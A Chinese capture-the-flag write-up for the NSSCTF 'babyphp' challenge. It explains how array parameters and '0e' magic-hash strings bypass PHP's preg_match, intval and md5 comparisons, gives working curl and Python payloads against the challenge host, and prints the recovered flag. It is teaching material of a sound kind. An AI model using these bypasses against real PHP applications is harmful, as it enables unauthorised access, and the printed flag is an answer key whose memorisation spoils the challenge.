# Writeup 4 [NSSCTF 2022 Spring Recruit]babyphp

该 Writeup 包含知识点、函数详解、绕过思路和最终解题步骤。



## 题目信息

- **题目名称**：babyphp
- **题目类型**：Web / PHP 代码审计
- **涉及知识点**：PHP 类型绕过、MD5 碰撞、正则匹配绕过、intval 函数特性

---

## 题目源码

```php
<?php
highlight_file(__FILE__);
include_once('flag.php');
if(isset($_POST['a']) && !preg_match('/[0-9]/', $_POST['a']) && intval($_POST['a'])){
    if(isset($_POST['b1']) && $_POST['b2']){
        if($_POST['b1'] != $_POST['b2'] && md5($_POST['b1']) === md5($_POST['b2'])){
            if($_POST['c1'] != $_POST['c2'] && is_string($_POST['c1']) && is_string($_POST['c2']) && md5($_POST['c1']) == md5($_POST['c2'])){
                echo $flag;
            }else{
                echo "yee";
            }
        }else{
            echo "nop";
        }
    }else{
        echo "go on";
    }
}else{
    echo "let's get some php";
}
?>
```

---

## 知识点与考点

### 1. PHP 类型松散特性

PHP 是一种弱类型语言，在不同函数处理不同类型参数时会有特殊行为，这是本题的核心考点。

### 2. preg_match 函数的缺陷

- `preg_match()` 期望第一个参数是正则表达式，第二个参数是**字符串**
- 如果第二个参数传入**数组**，PHP 会发出警告，但函数返回 `0`（而不是 `false` 或报错终止）
- 返回值 `0` 表示没有匹配成功，在布尔上下文中为 `false`

### 3. intval 函数的行为

- `intval()` 用于获取变量的整数值
- 对**字符串**：从开头解析数字，遇到非数字停止。如果第一个字符是非数字，则返回 `0`。
- 对**数组**：通常返回 `0`，但在某些 PHP 版本中对非空数组返回 `1`
- 对**布尔值**：`true` 返回 `1`，`false` 返回 `0`

### 4. md5 函数的数组绕过

- `md5()` 期望参数是字符串
- 如果传入数组，PHP 发出警告并返回 `NULL`
- 两个不同的数组传入 `md5()`，都返回 `NULL`，`NULL === NULL` 成立

### 5. MD5 弱碰撞（0e 绕过）

- PHP 使用 `==`（松散比较）时，字符串 `'0e12345'` 会被解释为科学计数法
- 科学计数法中 `0` 的任何次幂都是 `0`
- 两个不同的 `0e` 开头的 MD5 值，在 `==` 比较时被认为相等

### 6. MD5 强比较要求

- `===` 要求值和数据类型都完全相同
- 数组绕过返回的 `NULL === NULL` 恰好满足强比较

---

## 三层条件逐一分析

### 第一层：参数 a 的绕过

```php
isset($_POST['a']) && !preg_match('/[0-9]/', $_POST['a']) && intval($_POST['a'])
```

**条件解读**：

1. `a` 参数必须存在
2. `a` 中不能包含任何数字字符（0-9）
3. `intval(a)` 的结果必须为真（非零）

**难点**：

- 字符串如果包含数字，被正则拦截
- 字符串如果不包含数字，`intval()` 返回 `0`，不满足第三个条件
- 似乎存在矛盾

**绕过思路**：

- 让 `a` 以**数组**形式传递：`a[]=1`
- `preg_match()` 收到数组参数，发出警告并返回 `0`，`!0` 为 `true`
- 某些 PHP 版本中，`intval(非空数组)` 返回 `1`，满足第三个条件

**验证**：

- 实际执行时看到警告：
  **Warning**:  preg_match() expects parameter 2 to be string, array given in **/var/www/html/index.php** on line **4**
- 但条件判断通过，进入下一层

---

### 第二层：参数 b1 / b2 的绕过

```php
isset($_POST['b1']) && $_POST['b2'] && $_POST['b1'] != $_POST['b2'] && md5($_POST['b1']) === md5($_POST['b2'])
```

**条件解读**：

1. `b1` 和 `b2` 都必须存在
2. `b1` 和 `b2` 的值不相等
3. `md5(b1)` 和 `md5(b2)` 强相等（`===`）

**普通解法**：找到两个不同字符串，MD5 值完全相同（哈希碰撞），这很难实现

**绕过思路**：

- 让 `b1` 和 `b2` 都以**数组**形式传递：`b1[]=1`、`b2[]=2`
- `md5(数组)` 返回 `NULL`
- `NULL === NULL` 成立
- 两个数组本身不相等（`[1]` ≠ `[2]`）

**验证**：

- 实际执行时看到警告：出现 2 次 Warning：

   **Warning**:  md5() expects parameter 1 to be string, array given in **/var/www/html/index.php** on line **6**

   **Warning**:  md5() expects parameter 1 to be string, array given in **/var/www/html/index.php** on line **6**

- 但条件判断通过

---

### 第三层：参数 c1 / c2 的绕过

```php
$_POST['c1'] != $_POST['c2'] && is_string($_POST['c1']) && is_string($_POST['c2']) && md5($_POST['c1']) == md5($_POST['c2'])
```

**条件解读**：

1. `c1` 和 `c2` 的值不相等
2. `c1` 和 `c2` 必须是字符串类型（不允许用数组）
3. `md5(c1)` 和 `md5(c2)` 松散相等（`==`）

**绕过思路**：

- 利用 MD5 弱碰撞：找到两个不同字符串，MD5 值都以 `0e` 开头
- 例如：
  - `c1 = QNKCDZO` → MD5 = `0e830400451993494058024219903391`
  - `c2 = 240610708` → MD5 = `0e462097431906509019562988736854`
- 在 `==` 比较时，两个 `0e` 开头的字符串都被当作 `0`，所以相等

**常用 0e 碰撞字符串对**：

| 字符串      | MD5 值                           |
| ----------- | -------------------------------- |
| QNKCDZO     | 0e830400451993494058024219903391 |
| 240610708   | 0e462097431906509019562988736854 |
| s878926199a | 0e545993274517709034328855841020 |
| s155964671a | 0e342768416822451524974117254469 |

---

## 最终 Payload

### 方式一：curl 命令

```cmd
C:\Users\Administrator>curl -X POST http://node4.anna.nssctf.cn:24893/ -d "a[]=1" -d "b1[]=1" -d "b2[]=2" -d "c1=QNKCDZO" -d "c2=240610708"
```

运行结果：

```html
<code><span style="color: #000000">
<br />highlight_file</span><span style="color: #007700">(</span><span style="color: #0000BB">__FILE__</span><span style=<br />if(isset(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'a'</span><span style="color: #007700">])&amp;&amp;!</span><span style="color: #0000BB">preg_match</span><span style="color: #007700">(</span><span style="color: #DD0000">'/[0-9]/'</span><span style="color: #007700">,</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'a'</span><span style="color: #007700">])&amp;&amp;</span><span style="color: #0000BB">intval</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'a'</span><sp<br />&nbsp;&nbsp;&nbsp;&nbsp;if(isset(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'b1'</span><span style="color: #007700">])&amp;&amp;</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'b2'</span><span style="color: #007700"<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;if(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'b1'</span><span style="color: #007700">]!=</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'b2'</span><span style="color: #007700">]&amp;&amp;</span><span style="color: #0000BB">md5</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'b1'</span><span style="color: #007700">])===</span><span style="color: #0000BB">md5</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'b2'</span><span style="color: #<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;if(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'c1'</span><span style="color: #007700">]!=</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'c2'</span><span style="color: #007700">]&amp;&amp;</span><span style="color: #0000BB">is_string</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'c1'</span><span style="color: #007700">])&amp;&amp;</span><span style="color: #0000BB">is_string</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'c2'</span><span style="color: #007700">])&amp;&amp;</span><span style="color: #0000BB">md5</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #DD0000">'c1'</span><span style="color: #007700">])==</span><span style="color: #0000BB">md5</span><span style="color: #007700">(</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: <br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;echo&nbsp;</span><<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;echo&nbsp;</span><<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;echo&nbsp;</span><span style="color: #DD00<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;echo&nbsp;</span><span style="color: #DD0000">"go&nbsp;on"</span><<br />&nbsp;&nbsp;&nbsp;&nbsp;echo&nbsp;</span><span style="color: #DD0000">"let's&nbsp;get&nbsp;some&nbsp;php"</span><s<br /></span><span style="color: #0000BB">?&gt;</span>
</span>
</code><br />
<b>Warning</b>:  preg_match() expects parameter 2 to be string, array given in <b>/var/www/html/index.php</b> on line <b>4</b><br />
<br />
<b>Warning</b>:  md5() expects parameter 1 to be string, array given in <b>/var/www/html/index.php</b> on line <b>6</b><br />
<br />
<b>Warning</b>:  md5() expects parameter 1 to be string, array given in <b>/var/www/html/index.php</b> on line <b>6</b><br />
NSSCTF{3b44bffa-7ce9-46f7-9b57-7dc206eae9c5}
C:\Users\Administrator>
```

### 方式二：POST 表单格式

```
a[]=1&b1[]=1&b2[]=2&c1=QNKCDZO&c2=240610708
```

### 方式三：Python 脚本

```python
import requests

url = "http://node4.anna.nssctf.cn:24893/"
data = {
    'a[]': '1',
    'b1[]': '1',
    'b2[]': '2',
    'c1': 'QNKCDZO',
    'c2': '240610708'
}
r = requests.post(url, data=data)
print(r.text)
```

运行结果：

```python
<code><span style="color: #000000">
<br /></span><span style="color: #0000BB">?&gt;</span>
</span>
</code><br />
<b>Warning</b>:  preg_match() expects parameter 2 to be string, array given in <b>/var/www/html/index.php</b> on line <b>4</b><br />
<br />
<b>Warning</b>:  md5() expects parameter 1 to be string, array given in <b>/var/www/html/index.php</b> on line <b>6</b><br />
<br />
<b>Warning</b>:  md5() expects parameter 1 to be string, array given in <b>/var/www/html/index.php</b> on line <b>6</b><br />
NSSCTF{3b44bffa-7ce9-46f7-9b57-7dc206eae9c5}

进程已结束，退出代码为 0
```



---

## 关键函数速查表

|      函数      | 正常用法               | 传入数组时的行为                  |
| :------------: | ---------------------- | --------------------------------- |
| `preg_match()` | 返回匹配次数（0或1）   | 警告 + 返回 `0`                   |
|    `md5()`     | 返回32位十六进制字符串 | 警告 + 返回 `NULL`                |
|   `intval()`   | 返回整数值             | 通常返回 `0` 或 `1`（视版本而定） |

| 比较方式 | 说明                             | 示例                          |
| :------: | -------------------------------- | ----------------------------- |
|   `==`   | 松散比较，会进行类型转换         | `"0e123" == "0e456"` → `true` |
|  `===`   | 严格比较，值和数据类型都必须相同 | `NULL === NULL` → `true`      |

---

## 总结

这道题综合考察了 PHP 的多个绕过技巧：

1. **数据类型欺骗**：利用函数对参数错误数据类型的宽容行为（警告但不终止）
2. **数组绕过**：让 `preg_match()` 和 `md5()` 处理数组，获得预期的返回值
3. **MD5 碰撞**：强比较用数组返回 `NULL`，弱比较用 `0e` 开头的字符串
4. **逻辑矛盾破解**：第一层看似不可能的条件，通过数组参数巧妙化解

本题的精华在于：

**PHP 的警告不是错误，不会中断脚本执行**。正是这个特性，让数组参数成为绕过层层检查的“万能钥匙”。

---

✌✌✌
